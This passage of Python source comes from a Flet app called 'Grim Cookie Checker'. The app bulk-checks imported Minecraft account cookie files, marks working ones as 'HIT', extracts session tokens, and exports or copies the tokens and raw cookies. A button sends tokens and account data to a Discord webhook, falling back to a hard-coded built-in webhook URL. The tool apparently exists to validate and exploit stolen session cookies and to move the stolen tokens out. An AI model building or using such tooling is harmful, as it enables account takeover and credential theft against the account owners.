                toast("Stop the current bulk check first.", "#D97706")
                return
            failed_q = []
            for r in cookie_multi_state.get("all_results", []):
                if not r.get("ok") and r.get("raw_cookie"):
                    failed_q.append({
                        "label": r.get("label") or r.get("name") or "Cookie",
                        "raw_cookie": r["raw_cookie"],
                        "email": r.get("email", ""),
                        "cookie_count": 0,
                    })
            if not failed_q:
                toast("No failed cookies to retry.", "#D97706")
                return
            cookie_multi_state["queue"] = failed_q
            cookie_multi_state["raw_input"] = ""
            cookie_multi_state["total"] = len(failed_q)
            cookie_multi_state["file_label"] = f"Retry queue loaded • {len(failed_q)} failed cookie(s)"
            render_active_screen()
            toast(f"Loaded {len(failed_q)} failed cookies into queue!", "#0D9488")

        def _load_into_single_cookie(item):
            cookie_session.update({
                "raw_cookie": item.get("raw_cookie", ""),
                "token": item.get("token") or None,
                "name": item.get("name") if item.get("ok") else None,
                "uuid": item.get("uuid") if item.get("ok") else None,
                "email": item.get("email", "—"),
                "ownership": item.get("ownership", "—"),
                "capes": list(item.get("capes") or []),
                "donut": {
                    "available": item.get("money") not in (None, "—", "Unavailable", "Skipped (Fast)"),
                    "money_fmt": item.get("money", "Unavailable"),
                    "shards_fmt": "—",
                },
                "status": f"Valid ({item.get('ownership', 'OK')})" if item.get("ok") else "Loaded",
                "ok": item.get("ok"),
                "msg": f"Loaded {item.get('name')} from Bulk Cookie Check.",
            })
            if item.get("ok") and item.get("token"):
                session.update({
                    "token": item["token"],
                    "name": item["name"],
                    "uuid": item["uuid"],
                    "capes": list(item.get("capes") or []),
                    "donut": cookie_session["donut"],
                    "status": "Authorized (Cookie)",
                })
            switch_tab(0)
            toast(f"Loaded {item.get('name', 'cookie')} into Single Cookie!", "#0D9488")

        ck_paste = glass_input(
            "Paste Netscape Cookies (Separate multiple cookies with ===)",
            value=cookie_multi_state["raw_input"],
            hint="Or tap Import .txt / .zip above to load multiple cookie files...",
            multiline=True,
            min_lines=3,
            max_lines=6,
            on_change=lambda e: cookie_multi_state.__setitem__("raw_input", e.control.value or ""),
        )

        all_items = list(reversed(cookie_multi_state.get("all_results") or cookie_multi_state.get("results") or []))
        fmode = cookie_multi_state.get("filter_mode", "all")
        q = (cookie_multi_state.get("search_query") or "").strip().lower()

        hits_cnt = sum(1 for r in all_items if r.get("ok"))
        capes_cnt = sum(1 for r in all_items if r.get("ok") and len(r.get("capes") or []) > 0)
        fail_cnt = sum(1 for r in all_items if not r.get("ok"))

        filtered = []
        for r in all_items:
            if fmode == "hits" and not r.get("ok"):
                continue
            if fmode == "capes" and not (r.get("ok") and len(r.get("capes") or []) > 0):
                continue
            if fmode == "failed" and r.get("ok"):
                continue
            if q:
                hay = f"{r.get('name','')} {r.get('email','')} {r.get('uuid','')} {r.get('detail','')}".lower()
                if q not in hay:
                    continue
            filtered.append(r)

        def _chip(lbl, key):
            active = fmode == key
            return ft.Container(
                padding=ft.padding.symmetric(horizontal=10, vertical=6),
                border_radius=999,
                bgcolor=th["accent"] if active else th["surface_subtle"],
                border=ft.border.all(1, th["accent"] if active else th["card_border"]),
                on_click=lambda _, m=key: (cookie_multi_state.__setitem__("filter_mode", m), render_active_screen()),
                content=ft.Text(lbl, size=10, weight=ft.FontWeight.BOLD, color="#FFFFFF" if active else th["text_secondary"]),
            )

        cards = []
        if not all_items:
            cards.append(
                glass_card(
                    ft.Column(
                        [
                            ft.Icon(ICONS.LAYERS_OUTLINED, size=32, color=th["text_muted"]),
                            ft.Text("No Bulk Cookie Results Yet", size=13, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                            ft.Text("Import .txt cookie files, a .zip of cookies, or paste above, then tap Start Bulk Cookies.", size=11, color=th["text_muted"], text_align=ft.TextAlign.CENTER),
                        ],
                        horizontal_alignment=ft.CrossAxisAlignment.CENTER,
                        spacing=6,
                    ),
                    padding=18,
                )
            )
        elif not filtered:
            cards.append(glass_card(ft.Text("No results match the current filter/search.", size=12, color=th["text_muted"], text_align=ft.TextAlign.CENTER), padding=16))
        else:
            for item in filtered[:150]:
                ok = item["ok"]
                tok_val = item.get("token", "")
                cards.append(
                    glass_card(
                        ft.Row(
                            [
                                ft.Icon(ICONS.CHECK_CIRCLE if ok else ICONS.CANCEL, color="#10B981" if ok else "#EF4444", size=20),
                                ft.Column(
                                    [
                                        ft.Text(item["name"], size=13, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                                        ft.Text(f"{item.get('email', '—')} • {item['detail']}", size=11, color=th["text_secondary"]),
                                    ],
                                    spacing=1,
                                    expand=True,
                                ),
                                ft.Column(
                                    [
                                        badge_pill("HIT" if ok else "DEAD", "UNBANNED" if ok else "BANNED"),
                                        ft.Row(
                                            [
                                                ft.IconButton(
                                                    icon=ICONS.COPY,
                                                    icon_size=16,
                                                    icon_color=th["accent"],
                                                    tooltip="Copy MC Token",
                                                    disabled=not tok_val,
                                                    on_click=lambda _, t=tok_val: copy_text(t, "MC Token", sensitive=True),
                                                    style=ft.ButtonStyle(padding=4),
                                                ),
                                                ft.IconButton(
                                                    icon=ICONS.LOGIN,
                                                    icon_size=16,
                                                    icon_color="#10B981" if ok else th["text_muted"],
                                                    tooltip="Load in Single Cookie",
                                                    on_click=lambda _, it=item: _load_into_single_cookie(it),
                                                    style=ft.ButtonStyle(padding=4),
                                                ),
                                            ],
                                            spacing=0,
                                        ),
                                    ],
                                    horizontal_alignment=ft.CrossAxisAlignment.END,
                                    spacing=2,
                                ),
                            ],
                            spacing=10,
                        ),
                        padding=12,
                    )
                )

        pause_icon = ICONS.PLAY_ARROW if cookie_multi_state["paused"] else getattr(ICONS, "PAUSE", ICONS.HOURGLASS_TOP)
        autosave_note = (
            ft.Text(f"Auto-saved MC tokens: {cookie_multi_state['last_autosave']}", size=10, color="#10B981")
            if cookie_multi_state.get("last_autosave")
            else ft.Container()
        )

        return ft.Column(
            [
                section_label("COOKIE MODE • BULK COOKIE CHECK"),
                glass_card(
                    ft.Column(
                        [
                            ft.Row(
                                [
                                    ft.ElevatedButton(
                                        "Import .txt / .zip",
                                        icon=ICONS.UPLOAD_FILE,
                                        bgcolor=th["accent_soft"],
                                        color=th["accent"],
                                        expand=True,
                                        on_click=lambda _: bulk_cookie_picker.pick_files(
                                            dialog_title="Select Cookie .txt or .zip Files",
                                            allow_multiple=True,
                                            allowed_extensions=["txt", "zip"],
                                        ),
                                    ),
                                    ft.ElevatedButton(
                                        "Clear",
                                        icon=ICONS.CLEAR_ALL,
                                        bgcolor="#1FEF4444",
                                        color="#EF4444",
                                        on_click=lambda _: (
                                            cookie_multi_state.update({
                                                "queue": [],
                                                "raw_input": "",
                                                "results": [],
                                                "all_results": [],
                                                "processed": 0,
                                                "total": 0,
                                                "success": 0,
                                                "failed": 0,
                                                "filter_mode": "all",
                                                "search_query": "",
                                                "last_autosave": "",
                                                "file_label": "Queue cleared.",
                                                "status_msg": "Ready for bulk MC cookie check.",
                                            }),
                                            render_active_screen(),
                                        ),
                                    ),
                                ],
                                spacing=8,
                            ),
                            ft.Text(cookie_multi_state["file_label"], size=11, color=th["text_muted"]),
                            ck_paste,
                            ft.Row(
                                [
                                    ft.ElevatedButton("Export Hits", icon=ICONS.DOWNLOAD, bgcolor="#10B981", color="#FFFFFF", expand=True, on_click=_export_hits_tokens),
                                    ft.ElevatedButton("Copy Hits", icon=ICONS.CONTENT_COPY, bgcolor=th["accent_soft"], color=th["accent"], expand=True, on_click=_copy_hits_tokens),
                                ],
                                spacing=8,
                            ),
                            ft.Row(
                                [
                                    ft.ElevatedButton("Export .zip", icon=ICONS.SAVE, bgcolor=th["surface_subtle"], color=th["text_primary"], expand=True, on_click=_export_cookies_zip),
                                    ft.ElevatedButton("Report", icon=ICONS.BADGE, bgcolor=th["surface_subtle"], color=th["text_primary"], expand=True, on_click=_export_full_rep),
                                    ft.ElevatedButton("Retry Bad", icon=ICONS.REFRESH, bgcolor=th["surface_subtle"], color=th["text_primary"], expand=True, on_click=_retry_failed),
                                ],
                                spacing=6,
                            ),
                            ft.Row(
                                [
                                    stat_tile("PROCESSED", f"{cookie_multi_state['processed']}/{cookie_multi_state['total']}"),
                                    stat_tile("HITS", str(cookie_multi_state["success"]), "#10B981"),
                                    stat_tile("DEAD", str(cookie_multi_state["failed"]), "#EF4444"),
                                ],
                                spacing=8,
                            ),
                            ft.ProgressBar(
                                value=prog_val if cookie_multi_state["total"] > 0 else None,
                                color=th["accent"],
                                bgcolor=th["surface_subtle"],
                                visible=cookie_multi_state["active"] or cookie_multi_state["processed"] > 0,
                                border_radius=8,
                            ),
                            ft.Text(cookie_multi_state["status_msg"], size=12, color=th["text_secondary"], weight=ft.FontWeight.W_600),
                            autosave_note,
                            ft.Row(
                                [
                                    ft.Container(
                                        expand=True,
                                        content=gradient_btn(
                                            "Start Bulk Cookies" if not cookie_multi_state["active"] else ("Paused..." if cookie_multi_state["paused"] else "Checking..."),
                                            ICONS.PLAY_ARROW,
                                            ["#0D9488", "#0284C7"],
                                            run_bulk_cookie_check,
                                            loading=cookie_multi_state["active"] and not cookie_multi_state["paused"],
                                        ),
                                    ),
                                    ft.ElevatedButton(
                                        "Resume" if cookie_multi_state["paused"] else "Pause",
                                        icon=pause_icon,
                                        bgcolor=th["accent_soft"],
                                        color=th["accent"],
                                        height=46,
                                        disabled=not cookie_multi_state["active"],
                                        on_click=_toggle_pause,
                                    ),
                                    ft.ElevatedButton(
                                        "Stop",
                                        icon=ICONS.STOP,
                                        bgcolor="#1FEF4444",
                                        color="#EF4444",
                                        height=46,
                                        disabled=not cookie_multi_state["active"],
                                        on_click=cancel_bulk_cookie_check,
                                    ),
                                ],
                                spacing=6,
                            ),
                        ],
                        spacing=10,
                    )
                ),
                section_label("COOKIE RESULTS"),
                glass_card(
                    ft.Column(
                        [
                            ft.Row(
                                [
                                    _chip(f"All ({len(all_items)})", "all"),
                                    _chip(f"Hits ({hits_cnt})", "hits"),
                                    _chip(f"Capes ({capes_cnt})", "capes"),
                                    _chip(f"Dead ({fail_cnt})", "failed"),
                                ],
                                wrap=True,
                                spacing=6,
                                run_spacing=6,
                            ),
                            glass_input(
                                "Search Cookie Results",
                                value=cookie_multi_state["search_query"],
                                hint="Filter by MC name, email, or UUID...",
                                prefix_icon=ICONS.SEARCH,
                                on_change=lambda e: (cookie_multi_state.__setitem__("search_query", e.control.value or ""), render_active_screen()),
                            ),
                        ],
                        spacing=8,
                    ),
                    padding=12,
                ),
                *cards,
            ],
            spacing=12,
            scroll=ft.ScrollMode.AUTO,
        )

    def build_cookie_saved_screen():
        th = T()
        cat = cookie_vault_state["category"]
        q = cookie_vault_state["query"].lower()

        def seg_btn(label, key):
            active = cat == key
            ctrl = ft.Container(
                expand=True,
                alignment=ft.alignment.center,
                padding=ft.padding.symmetric(vertical=10),
                border_radius=12,
                bgcolor=th["accent"] if active else "transparent",
                ink=True,
                content=ft.Text(label, size=12, weight=ft.FontWeight.BOLD, color="#FFFFFF" if active else th["text_secondary"]),
            )
            ctrl.on_click = lambda _: (cookie_vault_state.__setitem__("category", key), render_active_screen())
            return ctrl

        filtered = []
        for idx, item in enumerate(saved_cookies):
            uname = (item.get("name") or "").lower()
            em = (item.get("email") or "").lower()
            uid = (item.get("uuid") or "").lower()
            ht = item.get("hypixel_tag", "IDLE")
            dt = item.get("donut_tag", "IDLE")
            if q and (q not in uname and q not in em and q not in uid):
                continue
            if cat == "BANNED" and not (ht in ("BANNED", "BLOCKED") or dt in ("BANNED", "BLOCKED")):
                continue
            if cat == "UNBANNED" and not (ht == "UNBANNED" or dt == "UNBANNED"):
                continue
            filtered.append((idx, item))

        cards_col = []
        if not filtered:
            cards_col.append(
                glass_card(
                    ft.Column(
                        [
                            ft.Icon(ICONS.BOOKMARK_BORDER, size=30, color=th["accent"]),
                            ft.Text(f"No {cat.title()} Saved Cookies", size=14, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                            ft.Text("Valid cookies checked in Single or Bulk Cookie mode are saved here automatically.", size=11, color=th["text_muted"], text_align=ft.TextAlign.CENTER),
                        ],
                        horizontal_alignment=ft.CrossAxisAlignment.CENTER,
                        spacing=6,
                    ),
                    padding=20,
                )
            )
        else:
            for real_idx, item in filtered:
                uname = item.get("name", "Unknown")
                uid = item.get("uuid", "—")
                raw_uid = uid.replace("-", "")
                em = item.get("email", "—")
                own = item.get("ownership", "Verified")
                capes = item.get("capes", []) or []
                money = item.get("donut_money", "Unavailable")

                def _mk_load(en):
                    def _fn(e):
                        cookie_session.update({
                            "raw_cookie": en.get("raw_cookie", ""),
                            "token": en.get("token"),
                            "name": en.get("name"),
                            "uuid": en.get("uuid"),
                            "email": en.get("email", "—"),
                            "ownership": en.get("ownership", "Verified"),
                            "capes": list(en.get("capes") or []),
                            "donut": {"available": en.get("donut_money", "Unavailable") != "Unavailable", "money_fmt": en.get("donut_money", "Unavailable"), "shards_fmt": en.get("donut_shards", "—")},
                            "status": f"Valid ({en.get('ownership', 'OK')})",
                            "ok": True,
                            "msg": f"Loaded {en.get('name')} from Cookie Vault.",
                        })
                        session.update({
                            "token": en.get("token"),
                            "name": en.get("name"),
                            "uuid": en.get("uuid"),
                            "capes": list(en.get("capes") or []),
                            "donut": cookie_session["donut"],
                            "status": "Authorized (Cookie)",
                        })
                        switch_tab(0)
                        toast(f"Loaded {en.get('name')}!", "#0D9488")
                    return _fn

                def _mk_del(ridx, nm):
                    def _fn(e):
                        if 0 <= ridx < len(saved_cookies):
                            saved_cookies.pop(ridx)
                            persist_saved_cookies()
                            render_active_screen()
                            toast(f"Removed {nm} from Cookie Vault.")
                    return _fn

                cards_col.append(
                    glass_card(
                        ft.Column(
                            [
                                ft.Row(
                                    [
                                        ft.Image(src=f"https://mc-heads.net/avatar/{raw_uid}/64", width=40, height=40, border_radius=10) if raw_uid else ft.Icon(ICONS.PERSON, size=36, color=th["accent"]),
                                        ft.Column(
                                            [
                                                ft.Text(uname, size=14, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                                                ft.Text(f"{em} • {own}", size=10, color=th["text_muted"]),
                                                ft.Text(f"Capes: {len(capes)} • Donut: {money}", size=11, color=th["text_secondary"]),
                                            ],
                                            spacing=1,
                                            expand=True,
                                        ),
                                        badge_pill(item.get("hypixel_tag", "IDLE"), item.get("hypixel_tag", "IDLE")),
                                    ],
                                    spacing=10,
                                ),
                                ft.Row(
                                    [
                                        ft.ElevatedButton("Load", icon=ICONS.LOGIN, bgcolor=th["accent_soft"], color=th["accent"], expand=True, on_click=_mk_load(item)),
                                        ft.IconButton(icon=ICONS.COPY, icon_color="#10B981", tooltip="Copy MC Token", on_click=lambda _, t=item.get("token", ""): copy_text(t, "MC Token", sensitive=True)),
                                        ft.IconButton(icon=ICONS.KEY, icon_color=th["accent"], tooltip="Copy Raw Cookie", on_click=lambda _, c=item.get("raw_cookie", ""): copy_text(c, "Raw Cookie", sensitive=True)),
                                        ft.IconButton(
                                            icon=ICONS.SEND,
                                            icon_color=th["accent"],
                                            tooltip="Send CV2 Webhook",
                                            on_click=lambda _, en=item: (
                                                toast("Configure Webhook URL in Settings first.", "#D97706")
                                                if not (webhook_cfg.get("cookie_url") or INBUILT_COOKIE_WEBHOOK_URL)
                                                else threading.Thread(
                                                    target=lambda: toast(
                                                        send_discord_cv2_webhook(
                                                            webhook_cfg.get("cookie_url") or INBUILT_COOKIE_WEBHOOK_URL,
                                                            category="Cookie Vault CV2",
                                                            display_name=en.get("name"),
                                                            account_id=en.get("uuid"),
                                                            token=en.get("token"),
                                                            account_status=f"Saved Cookie ({en.get('ownership', 'Verified')})",
                                                            hyp_res=(en.get("hypixel_tag", "IDLE"), en.get("hypixel_detail", ""), "—", "—"),
                                                            don_res=(en.get("donut_tag", "IDLE"), en.get("donut_detail", ""), "—", "—"),
                                                            capes=en.get("capes") or [],
                                                            donut_stats={"available": en.get("donut_money", "Unavailable") != "Unavailable", "money_fmt": en.get("donut_money", "Unavailable"), "shards_fmt": en.get("donut_shards", "—")},
                                                            emojis=cv2_emojis,
                                                            attach_token_file=app_settings["attach_token_file"],
                                                        )[1],
                                                        "#059669",
                                                    ),
                                                    daemon=True,
                                                ).start()
                                            ),
                                        ),
                                        ft.IconButton(icon=ICONS.DELETE_OUTLINE, icon_color="#EF4444", tooltip="Delete", on_click=_mk_del(real_idx, uname)),
                                    ],
                                    spacing=4,
                                ),
                            ],
                            spacing=8,
                        ),
                        padding=14,
                    )
                )

        return ft.Column(
            [
                ft.Row(
                    [
                        section_label(f"SAVED COOKIES ({len(filtered)}/{len(saved_cookies)})"),
                        ft.Row(
                            [
                                ft.IconButton(
                                    icon=ICONS.SAVE,
                                    icon_color=th["accent"],
                                    icon_size=20,
                                    tooltip="Export Filtered Cookies (.zip)",
                                    on_click=lambda _: (
                                        (lambda res: toast(f"Saved ZIP → {res[0]}", "#059669") if res[0] else toast(res[1], "#D97706"))(
                                            export_valid_cookies_zip(
                                                [{"ok": True, "name": it.get("name"), "raw_cookie": it.get("raw_cookie", "")} for _, it in filtered],
                                                filename=f"vault_{cat.lower()}_cookies.zip",
                                            )
                                        )
                                    ),
                                ),
                                ft.IconButton(
                                    icon=ICONS.DOWNLOAD,
                                    icon_color="#10B981",
                                    icon_size=20,
                                    tooltip="Export Filtered MC Tokens (1/line)",
                                    on_click=lambda _: trigger_text_export(
                                        build_clean_vault_tokens_export([it for _, it in filtered]),
                                        f"{len(filtered)} cookie MC tokens (1/line)",
                                        f"cookie_vault_{cat.lower()}_hits.txt",
                                        copy_to_clip=True,
                                    ),
                                ),
                                ft.IconButton(
                                    icon=ICONS.REFRESH,
                                    icon_color=th["accent"],
                                    icon_size=20,
                                    tooltip="Refresh Cookie Vault",
                                    on_click=lambda _: (load_encrypted_data(), render_active_screen(), toast("Cookie vault refreshed!")),
                                ),
                            ],
                            spacing=0,
                        ),
                    ],
                    alignment=ft.MainAxisAlignment.SPACE_BETWEEN,
                ),
                glass_card(ft.Row([seg_btn("All", "ALL"), seg_btn("Banned", "BANNED"), seg_btn("Unbanned", "UNBANNED")], spacing=4), padding=6, radius=16),
                glass_input(
                    "Search Saved Cookies",
                    value=cookie_vault_state["query"],
                    hint="Filter by username, email, or UUID...",
                    prefix_icon=ICONS.SEARCH,
                    on_change=lambda e: (cookie_vault_state.__setitem__("query", e.control.value or ""), render_active_screen()),
                ),
                *cards_col,
            ],
            spacing=12,
            scroll=ft.ScrollMode.AUTO,
        )

    def build_info_screen():
        th = T()

        dev_card = glass_card(
            ft.Column(
                [
                    ft.Row(
                        [
                            ft.Container(
                                width=52,
                                height=52,
                                border_radius=16,
                                bgcolor="#2EFFFFFF",
                                border=ft.border.all(1.5, "#66FFFFFF"),
                                alignment=ft.alignment.center,
                                content=ft.Icon(ICONS.VERIFIED, color="#FFFFFF", size=26),
                            ),
                            ft.Column(
                                [
                                    ft.Text(OWNER_NAME, size=19, weight=ft.FontWeight.BOLD, color="#FFFFFF"),
                                    ft.Text("Lead Developer & Architect • Grim Brand", size=11, color="#E0E7FF"),
                                ],
                                spacing=2,
                                expand=True,
                            ),
                        ],
                        spacing=12,
                    ),
                    ft.Divider(height=1, color="#33FFFFFF"),
                    ft.Row(
                        [
                            ft.Column(
                                [
                                    ft.Text("DISCORD", size=10, color="#C7D2FE", weight=ft.FontWeight.W_600),
                                    ft.Text(OWNER_DISCORD_USER, size=13, color="#FFFFFF", weight=ft.FontWeight.BOLD),
                                ],
                                spacing=1,
                                expand=True,
                            ),
                            ft.Column(
                                [
                                    ft.Text("DISCORD ID", size=10, color="#C7D2FE", weight=ft.FontWeight.W_600),
                                    ft.Text(OWNER_DISCORD_ID, size=12, color="#FFFFFF", weight=ft.FontWeight.BOLD, selectable=True),
                                ],
                                spacing=1,
                                expand=True,
                            ),
                        ]
                    ),
                    ft.Row(
                        [
                            ft.ElevatedButton(
                                "Copy Username",
                                icon=ICONS.COPY,
                                bgcolor="#FFFFFF",
                                color="#4F46E5",
                                expand=True,
                                on_click=lambda _: copy_text(OWNER_DISCORD_USER, "Discord username"),
                            ),
                            ft.ElevatedButton(
                                "Copy ID",
                                icon=ICONS.BADGE,
                                bgcolor="#2EFFFFFF",
                                color="#FFFFFF",
                                expand=True,
                                on_click=lambda _: copy_text(OWNER_DISCORD_ID, "Discord ID"),
                            ),
                        ],
                        spacing=10,
                    ),
                ],
                spacing=12,
            ),
            gradient=ft.LinearGradient(
                begin=ft.alignment.top_left,
                end=ft.alignment.bottom_right,
                colors=th["credit_grad"],
            ),
            border_color="#44FFFFFF",
        )

        # Key Features list
        feature_rows = []
        for idx, (fname, fdesc) in enumerate(KEY_FEATURES_LIST):
            feature_rows.append(
                ft.Column(
                    [
                        ft.Text(f"• {fname}", size=13, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                        ft.Text(fdesc, size=11, color=th["text_secondary"]),
                    ],
                    spacing=1,
                )
            )
            if idx < len(KEY_FEATURES_LIST) - 1:
                feature_rows.append(ft.Divider(height=1, color=th["divider"]))

        # Developer Support Transparent Disclosure
        disclosure_card = glass_card(
            ft.Column(
                [
                    ft.Row(
                        [
                            ft.Icon(ICONS.VOLUNTEER_ACTIVISM, color=th["accent"], size=18),
                            ft.Text("Developer Support Notice", size=13, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                        ],
                        spacing=8,
                    ),
                    ft.Text(DEVELOPER_SUPPORT_DISCLOSURE, size=11, color=th["text_secondary"]),
                ],
                spacing=6,
            ),
            padding=14,
        )

        # What's New Section
        whats_new_cards = []
        if not WHATS_NEW_UPDATES:
            whats_new_cards.append(
                glass_card(
                    ft.Text("No announcements yet. Future updates will appear here.", size=12, color=th["text_muted"]),
                    padding=16,
                )
            )
        else:
            for upd in WHATS_NEW_UPDATES:
                header_row = [
                    ft.Text(upd["version"], size=12, weight=ft.FontWeight.BOLD, color=th["accent"]),
                    ft.Text("•", size=12, color=th["text_muted"]),
                    ft.Text(upd["date"], size=11, color=th["text_muted"], expand=True),
                ]
                if upd.get("is_new"):
                    header_row.append(
                        ft.Container(
                            bgcolor="#10B981",
                            border_radius=999,
                            padding=ft.padding.symmetric(horizontal=8, vertical=2),
                            content=ft.Text("NEW", size=10, weight=ft.FontWeight.BOLD, color="#FFFFFF"),
                        )
                    )
                whats_new_cards.append(
                    glass_card(
                        ft.Column(
                            [
                                ft.Row(header_row, spacing=6),
                                ft.Text(upd["title"], size=14, weight=ft.FontWeight.BOLD, color=th["text_primary"]),
                                ft.Text(upd["description"], size=12, color=th["text_secondary"]),
                            ],
                            spacing=6,
                        ),
                        padding=14,
                    )
                )

        return ft.Column(
            [
                section_label("DEVELOPER & CREDITS"),
                dev_card,
                section_label("KEY FEATURES"),
                glass_card(ft.Column(feature_rows, spacing=8), padding=14),
                disclosure_card,
                section_label("WHAT'S NEW"),
                *whats_new_cards,
            ],
            spacing=12,
            scroll=ft.ScrollMode.AUTO,
        )

    # ===================== SHELL, NAVIGATION & THEME ENGINE =====================
    content_switcher = ft.AnimatedSwitcher(
        content=ft.Container(),
        transition=ft.AnimatedSwitcherTransition.FADE,
        duration=220,
        reverse_duration=140,
        switch_in_curve=ft.AnimationCurve.EASE_OUT,
        switch_out_curve=ft.AnimationCurve.EASE_IN,
    )

    top_bar_container = ft.Container()
    bg_shell = ft.Container(expand=True, animate=ft.Animation(300, "easeOut"))

    def _build_nav_destinations():
        if app_mode["mode"] == "cookie":
            return [
                ft.NavigationBarDestination(icon=ICONS.KEY, selected_icon=ICONS.KEY, label="Cookie"),
                ft.NavigationBarDestination(icon=ICONS.LAYERS_OUTLINED, selected_icon=ICONS.LAYERS, label="Bulk"),
                ft.NavigationBarDestination(icon=ICONS.SHIELD_OUTLINED, selected_icon=ICONS.SHIELD, label="Bans"),
                ft.NavigationBarDestination(icon=ICONS.BOOKMARK_BORDER, selected_icon=ICONS.BOOKMARK, label="Saved"),
                ft.NavigationBarDestination(icon=ICONS.SETTINGS_OUTLINED, selected_icon=ICONS.SETTINGS, label="Settings"),
            ]
        return [
            ft.NavigationBarDestination(icon=ICONS.PERSON_OUTLINE, selected_icon=ICONS.PERSON, label="Single"),
            ft.NavigationBarDestination(icon=ICONS.LAYERS_OUTLINED, selected_icon=ICONS.LAYERS, label="Multi"),
            ft.NavigationBarDestination(icon=ICONS.SHIELD_OUTLINED, selected_icon=ICONS.SHIELD, label="Bans"),
            ft.NavigationBarDestination(icon=ICONS.BOOKMARK_BORDER, selected_icon=ICONS.BOOKMARK, label="Saved"),
            ft.NavigationBarDestination(icon=ICONS.SETTINGS_OUTLINED, selected_icon=ICONS.SETTINGS, label="Settings"),
        ]

    def switch_app_mode(target_mode):
        if target_mode not in ("token", "cookie"):
            return
        app_mode["mode"] = target_mode
        nav_state["index"] = 0
        nav_bar.destinations = _build_nav_destinations()
        nav_bar.selected_index = 0
        page.drawer = build_drawer()
        render_shell_header()
        render_active_screen()
        toast(
            "Switched to MC Cookie Checker Menu!" if target_mode == "cookie" else "Switched to MC Token Checker Menu!",
            "#0D9488" if target_mode == "cookie" else "#4F46E5",
        )

    def render_shell_header():
        th = T()
        is_cookie = app_mode["mode"] == "cookie"
        active_name = cookie_session["name"] if is_cookie else session["name"]
        logged = bool((cookie_session["token"] and cookie_session["name"]) if is_cookie else (session["token"] and session["name"]))
        pill_bg, pill_fg, _ = tag_colors("UNBANNED" if logged else "IDLE")
        top_bar_container.bgcolor = th["glass_bg"]
        top_bar_container.border = ft.border.only(bottom=ft.BorderSide(1, th["glass_border"]))
        top_bar_container.padding = ft.padding.only(left=6, right=6, top=12, bottom=8)
        top_bar_container.content = ft.Row(
            [
                ft.IconButton(
                    icon=ICONS.MENU,
                    icon_color=th["text_primary"],
                    icon_size=22,
                    style=ft.ButtonStyle(padding=4),
                    on_click=lambda _: open_drawer(),
                ),
                ft.Column(
                    [
                        ft.Text(
                            "Grim Cookie" if is_cookie else APP_TITLE,
                            size=15,
                            weight=ft.FontWeight.BOLD,
                            color=th["text_primary"],
                            max_lines=1,
                            overflow=ft.TextOverflow.ELLIPSIS,
                        ),
                        ft.Text(
                            "COOKIE MODE • v7.7" if is_cookie else APP_SUBTITLE.upper(),
                            size=9,
                            weight=ft.FontWeight.BOLD,
                            color="#14B8A6" if is_cookie else th["accent"],
                            max_lines=1,
                            overflow=ft.TextOverflow.ELLIPSIS,
                        ),
                    ],
                    spacing=0,
                    expand=True,
                ),
                ft.Container(
                    bgcolor=pill_bg,
                    padding=ft.padding.symmetric(horizontal=8, vertical=4),
                    border_radius=999,
                    content=ft.Text(
                        (active_name or ("Cookie" if is_cookie else "Guest"))[:12],
                        size=10,
                        weight=ft.FontWeight.BOLD,
                        color=pill_fg,
                        max_lines=1,
                    ),
                ),
                ft.IconButton(
                    icon=ICONS.LIGHT_MODE if theme_state["name"] == "dark" else ICONS.DARK_MODE,
                    icon_color=th["text_primary"],
                    icon_size=19,
                    style=ft.ButtonStyle(padding=4),
                    tooltip="Toggle Dark/Light Theme",
                    on_click=lambda _: (
                        theme_state.__setitem__("name", "light" if theme_state["name"] == "dark" else "dark"),
                        storage_set(STORAGE_KEY_THEME, theme_state["name"]),
                        apply_theme_global(),
                    ),
                ),
                ft.IconButton(
                    icon=ICONS.INFO_OUTLINE,
                    icon_color=th["accent"] if nav_state["index"] == 5 else th["text_primary"],
                    icon_size=19,
                    style=ft.ButtonStyle(padding=4),
                    tooltip="About & What's New",
                    on_click=lambda _: switch_tab(5),
                ),
            ],
            spacing=2,
            vertical_alignment=ft.CrossAxisAlignment.CENTER,
        )

    def render_active_screen():
        idx = nav_state["index"]
        if app_mode["mode"] == "cookie":
            builders = [
                build_cookie_single_screen,
                build_cookie_bulk_screen,
                build_ban_screen,
                build_cookie_saved_screen,
                build_settings_screen,
                build_info_screen,
            ]
        else:
            builders = [
                build_single_screen,
                build_multi_screen,
                build_ban_screen,
                build_saved_screen,
                build_settings_screen,
                build_info_screen,
            ]
        content_switcher.content = builders[idx]()
        try:
            page.update()
        except Exception:
            pass

    def switch_tab(idx):
        nav_state["index"] = idx
        if idx < 5:
            nav_bar.selected_index = idx
        render_shell_header()
        render_active_screen()

    def open_drawer():
        page.drawer.open = True
        page.update()

    def on_drawer_change(e):
        idx = e.control.selected_index
        page.drawer.open = False
        if idx == 0:
            next_mode = "token" if app_mode["mode"] == "cookie" else "cookie"
            switch_app_mode(next_mode)
            return
        if idx == 7:
            clear_active_session()
            return
        switch_tab(idx - 1)

    def build_drawer():
        th = T()
        is_cookie = app_mode["mode"] == "cookie"
        swap_icon = getattr(ICONS, "SWAP_HORIZ", ICONS.REFRESH)
        if is_cookie:
            return ft.NavigationDrawer(
                bgcolor=th["page_bg"],
                on_change=on_drawer_change,
                controls=[
                    ft.Container(
                        padding=18,
                        margin=ft.margin.only(left=12, right=12, top=28, bottom=12),
                        border_radius=18,
                        gradient=ft.LinearGradient(colors=["#0F766E", "#0284C7", "#4F46E5"]),
                        content=ft.Column(
                            [
                                ft.Text("Grim Cookie Checker", size=18, weight=ft.FontWeight.BOLD, color="#FFFFFF"),
                                ft.Text(f"MC Cookie Mode • v{APP_VERSION} • by {OWNER_NAME}", size=11, color="#CCFBF1"),
                            ],
                            spacing=2,
                        ),
                    ),
                    ft.NavigationDrawerDestination(icon=swap_icon, selected_icon=swap_icon, label="Switch to Token Checker"),
                    ft.Divider(thickness=1, color=th["divider"]),
                    ft.NavigationDrawerDestination(icon=ICONS.KEY, selected_icon=ICONS.KEY, label="Single Cookie Check"),
                    ft.NavigationDrawerDestination(icon=ICONS.LAYERS_OUTLINED, selected_icon=ICONS.LAYERS, label="Bulk Cookie Check"),
                    ft.NavigationDrawerDestination(icon=ICONS.SHIELD_OUTLINED, selected_icon=ICONS.SHIELD, label="Cookie Ban Check"),
